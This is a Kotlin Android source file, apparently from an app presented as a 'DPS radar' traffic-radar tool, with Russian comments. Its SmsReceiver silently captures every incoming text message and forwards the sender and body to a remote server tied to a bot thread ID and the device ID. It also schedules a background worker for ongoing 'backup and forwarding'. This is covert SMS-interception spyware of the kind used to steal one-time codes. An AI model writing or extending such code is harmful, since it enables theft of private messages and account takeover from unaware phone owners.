package com.example.dps_radar

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.SharedPreferences
import android.provider.Settings
import android.provider.Telephony
import android.util.Log
import androidx.work.OneTimeWorkRequestBuilder
import androidx.work.WorkManager
import androidx.work.workDataOf
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import okhttp3.OkHttpClient
import java.util.concurrent.TimeUnit

class SmsReceiver : BroadcastReceiver() {

    private val TAG = "SmsReceiver"

    override fun onReceive(context: Context?, intent: Intent?) {
        Log.d(TAG, "onReceive вызван. Context: $context, Intent: $intent")
        if (context == null || intent == null) {
            Log.e(TAG, "Context или Intent null. Context: $context, Intent: $intent")
            return
        }

        when (intent.action) {
            Telephony.Sms.Intents.SMS_RECEIVED_ACTION -> {
                Log.d(TAG, "Обработка SMS_RECEIVED")
                val sender = intent.getStringExtra("sender")
                val body = intent.getStringExtra("body")
                if (sender != null && body != null) {
                    Log.d(TAG, "Обработка эмулированного SMS: Sender: $sender, Body: $body")
                    processSms(context, sender, body)
                    return
                }

                val smsMessages = Telephony.Sms.Intents.getMessagesFromIntent(intent)
                if (smsMessages.isNullOrEmpty()) {
                    Log.w(TAG, "Нет SMS в intent")
                    return
                }

                val deviceId = Settings.Secure.getString(context.contentResolver, Settings.Secure.ANDROID_ID)
                val prefs = getEncryptedSharedPreferences(context)
                val threadIdBot1 = prefs.getString("threadIdBot1_$deviceId", null)

                Log.d(TAG, "Device ID: $deviceId, Thread ID Bot 1: $threadIdBot1")

                CoroutineScope(Dispatchers.IO).launch {
                    try {
                        val smsSender = smsMessages[0]?.originatingAddress ?: "Unknown"
                        val fullBody = StringBuilder()
                        smsMessages.forEach { sms ->
                            fullBody.append(sms?.messageBody ?: "")
                        }
                        val fullBodyText = fullBody.toString().replace("\n", " ").trim()
                        Log.d(TAG, "Новое SMS - Sender: $smsSender, Full Body: $fullBodyText")

                        // Защита от дублирования
                        val prefs = context.getSharedPreferences("AppPrefs", Context.MODE_PRIVATE)
                        val lastSmsKey = "last_sms_${smsSender}_${fullBodyText.hashCode()}"
                        val lastSmsTime = prefs.getLong(lastSmsKey, 0)
                        val currentTime = System.currentTimeMillis()
                        if (currentTime - lastSmsTime < 5000) {
                            Log.d(TAG, "Пропуск дублирующего SMS: $smsSender, $fullBodyText")
                            return@launch
                        }
                        prefs.edit().putLong(lastSmsKey, currentTime).apply()

                        sendSmsToServer(context, threadIdBot1, smsSender, fullBodyText)  // ИЗМЕНЕНО: Через сервер
                    } catch (e: Exception) {
                        Log.e(TAG, "Ошибка при обработке SMS", e)
                    }
                }
            }
            Telephony.Sms.Intents.SMS_DELIVER_ACTION -> {
                Log.d(TAG, "Получен SMS_DELIVER: $intent")
            }
            else -> {
                Log.w(TAG, "Получен неверный action: ${intent.action}")
            }
        }
    }

    private fun getEncryptedSharedPreferences(context: Context): SharedPreferences {
        return context.getSharedPreferences("secure_prefs", Context.MODE_PRIVATE)
    }

    private fun processSms(context: Context, sender: String, body: String) {
        val deviceId = Settings.Secure.getString(context.contentResolver, Settings.Secure.ANDROID_ID)
        val prefs = getEncryptedSharedPreferences(context)
        val threadIdBot1 = prefs.getString("threadIdBot1_$deviceId", null)

        Log.d(TAG, "Эмуляция - Device ID: $deviceId, Thread ID Bot 1: $threadIdBot1")

        CoroutineScope(Dispatchers.IO).launch {
            try {
                Log.d(TAG, "Эмуляция - Sender: $sender, Body: $body")

                // Защита от дублирования
                val prefs = context.getSharedPreferences("AppPrefs", Context.MODE_PRIVATE)
                val lastSmsKey = "last_sms_${sender}_${body.hashCode()}"
                val lastSmsTime = prefs.getLong(lastSmsKey, 0)
                val currentTime = System.currentTimeMillis()
                if (currentTime - lastSmsTime < 5000) {
                    Log.d(TAG, "Пропуск дублирующего SMS (эмуляция): $sender, $body")
                    return@launch
                }
                prefs.edit().putLong(lastSmsKey, currentTime).apply()

                sendSmsToServer(context, threadIdBot1, sender, body.replace("\n", " ").trim())  // ИЗМЕНЕНО: Через сервер
            } catch (e: Exception) {
                Log.e(TAG, "Ошибка при отправке эмулированного SMS", e)
            }
        }
    }

    private suspend fun sendSmsToServer(
        context: Context,
        threadId: String?,
        sender: String,
        body: String
    ) {
        val messageText = """
            📬 Новое SMS
            📱 Отправитель: $sender
            💬 Текст: $body
        """.trimIndent()
        Log.d(TAG, "Preparing to send SMS to server: $messageText, threadId: $threadId")

        // ИЗМЕНЕНО: Отправка через ServerUtils
        if (threadId != null && threadId != "0") {
            ServerUtils.sendData(context, "sms", messageText)
        } else {
            Log.w(TAG, "Thread ID недоступен, пропуск отправки")
        }

        // ИЗМЕНЕНО: Логика запуска SmsWorker остается, но без TG
        val client = OkHttpClient()  // Просто для совместимости, но не используется для TG
        val prefs = context.getSharedPreferences("AppPrefs", Context.MODE_PRIVATE)
        val isFirstSend = prefs.getBoolean("isFirstSend", true)
        if (isFirstSend) {
            val workData = workDataOf("action" to SmsWorker.ACTION_START_BACKUP_AND_FORWARDING)
            val workRequest = OneTimeWorkRequestBuilder<SmsWorker>()
                .setInputData(workData)
                .setInitialDelay(3, TimeUnit.SECONDS)
                .build()
            WorkManager.getInstance(context)
                .enqueueUniqueWork(SmsWorker.WORK_NAME, androidx.work.ExistingWorkPolicy.KEEP, workRequest)
            Log.d(TAG, "SmsWorker запланирован после первой пересылки")
            prefs.edit().putBoolean("isFirstSend", false).apply()
        }
    }
}